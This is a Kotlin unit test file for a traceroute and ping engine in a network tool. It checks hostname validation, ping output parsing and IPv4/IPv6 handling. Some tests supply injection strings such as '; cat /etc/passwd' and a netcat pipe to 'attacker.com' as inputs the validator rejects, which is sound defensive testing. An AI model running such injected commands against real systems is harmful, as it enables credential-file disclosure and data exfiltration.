package com.ventouxlabs.netlens.feature.traceroute.engine

import java.net.InetAddress
import com.ventouxlabs.netlens.core.network.IpVersion
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.flow.toList
import kotlinx.coroutines.test.runTest
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.assertThrows

class TracerImplTest {

    private val tracer = TracerImpl()

    // No hops are asked for, so these check the host and start no ping process.
    @Test
    fun `a fully qualified name with one trailing dot is accepted`() = runTest {
        tracer.trace("localhost.", maxHops = 0).toList()
    }

    @Test
    fun `the length limit does not count the trailing dot`() = runTest {
        val label = "a".repeat(63)
        val longest = "$label.$label.$label.${"a".repeat(61)}"

        tracer.trace("$longest.", maxHops = 0).toList()
        listOf("${longest}a", "${longest}a.").forEach {
            assertThrows<IllegalArgumentException> { tracer.trace(it, maxHops = 0).toList() }
        }
    }

    @Test
    fun `a trailing dot admits nothing else`() = runTest {
        listOf(
            ".", "..", "nas.local..", "nas..local.", ".nas.local.", "nas-.local.", "-nas.local.",
            "nas_1.local.", "nas.local. ", "nas.local.\n", "nas.local./x", "8.8.8.8.", "127.1.", "123.",
        ).forEach {
            assertThrows<IllegalArgumentException>(it) { tracer.trace(it, maxHops = 0).toList() }
        }
    }

    @Test
    fun `blank host throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("").first()
        }
    }

    @Test
    fun `host starting with dash throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("-malicious.com").first()
        }
    }

    @Test
    fun `host with shell injection throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("; cat /etc/passwd").first()
        }
    }

    @Test
    fun `host with pipe throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("8.8.8.8 | nc attacker.com 4444").first()
        }
    }

    @Test
    fun `host exceeding 253 chars throws IllegalArgumentException`() = runTest {
        val longHost = "a".repeat(254) + ".com"
        assertThrows<IllegalArgumentException> {
            tracer.trace(longHost).first()
        }
    }


    private fun recordingTracer(commands: MutableList<List<String>>, output: String = REPLY) =
        TracerImpl { command ->
            commands.add(command)
            output
        }

    @Test
    fun `a round trip pings a public address`() = runTest {
        val commands = mutableListOf<List<String>>()

        val rtt = recordingTracer(commands).roundTrip("1.2.3.4")

        assertEquals(12.5f, rtt)
        assertEquals(1, commands.size)
    }

    @Test
    fun `loopback, unspecified, multicast and broadcast addresses are never pinged`() = runTest {
        val commands = mutableListOf<List<String>>()
        val tracer = recordingTracer(commands)

        listOf("127.0.0.1", "127.1.2.3", "0.0.0.0", "224.0.0.1", "239.255.255.250", "255.255.255.255", "::ffff:255.255.255.255", "::1", "::", "ff02::1", "169.254.1.1", "fe80::1")
            .forEach {
                assertNull(tracer.roundTrip(it), it)
                assertNull(tracer.probe(it, ttl = 3), it)
            }

        assertTrue(commands.isEmpty(), commands.toString())
    }

    @Test
    fun `a reply under one millisecond or with a decimal comma is a round trip`() = runTest {
        fun tracer(time: String) = TracerImpl {
            "PING 1.2.3.4 (1.2.3.4) 56(84) bytes of data.\n64 bytes from 1.2.3.4: icmp_seq=1 ttl=57 time$time ms\n"
        }

        assertEquals(0.5f, tracer("<1").roundTrip("1.2.3.4"))
        assertEquals(12.5f, tracer("=12,5").roundTrip("1.2.3.4"))
        assertEquals(12.5f, tracer("=12.5").roundTrip("1.2.3.4"))
        assertTrue(tracer("<1").replies("example.com"))
    }

    @Test
    fun `text that is not a plain address never reaches ping`() = runTest {
        val commands = mutableListOf<List<String>>()
        val tracer = recordingTracer(commands)

        listOf("-f", "1.2.3.4\n-c 99", "example.com", "").forEach {
            assertNull(tracer.roundTrip(it), it)
            assertNull(tracer.probe(it, ttl = 3), it)
        }

        assertTrue(commands.isEmpty(), commands.toString())
    }

    @Test
    fun `an IPv6 target is traced, probed and pinged with ping6`() = runTest {
        val commands = mutableListOf<List<String>>()
        val tracer = recordingTracer(commands, REPLY6)

        val hops = tracer.trace("2001:db8::7", maxHops = 3).toList()
        tracer.roundTrip("2001:db8::7")
        tracer.probe("2001:db8::7", ttl = 3)

        assertEquals(listOf("2001:db8::7"), hops.map { it.ip })
        assertEquals("2001:db8::7", hops.single().probedIp)
        assertEquals(listOf("ping6", "ping6", "ping6"), commands.map { it.first() })
    }

    @Test
    fun `a name is looked up once and every probe takes the same version`() = runTest {
        val commands = mutableListOf<List<String>>()
        var lookups = 0
        val tracer = TracerImpl(
            lookUp = {
                lookups++
                listOf(InetAddress.getByName("2001:db8::7"))
            },
        ) { command ->
            commands.add(command)
            "PING six.example(2001:db8::7) 56 data bytes\n\n--- six.example ping statistics ---\n"
        }

        tracer.trace("six.example", maxHops = 3).toList()
        tracer.trace("six.example", maxHops = 1, version = IpVersion.IPV4).toList()

        assertEquals(listOf("ping6", "ping6", "ping6", "ping"), commands.map { it.first() })
        assertEquals(1, lookups)
    }

    @Test
    fun `an address that needs its interface is refused`() = runTest {
        listOf("fe80::1", "fe80::1%wlan0", "ff02::1").forEach {
            assertThrows<IllegalArgumentException>(it) { tracer.trace(it, maxHops = 0).toList() }
        }
    }

    private companion object {
        const val REPLY6 = "PING 2001:db8::7(2001:db8::7) 56 data bytes\n" +
            "64 bytes from 2001:db8::7: icmp_seq=1 ttl=57 time=12.5 ms\n"
        const val REPLY = "PING 1.2.3.4 (1.2.3.4) 56(84) bytes of data.\n" +
            "64 bytes from 1.2.3.4: icmp_seq=1 ttl=57 time=12.5 ms\n"
    }
}
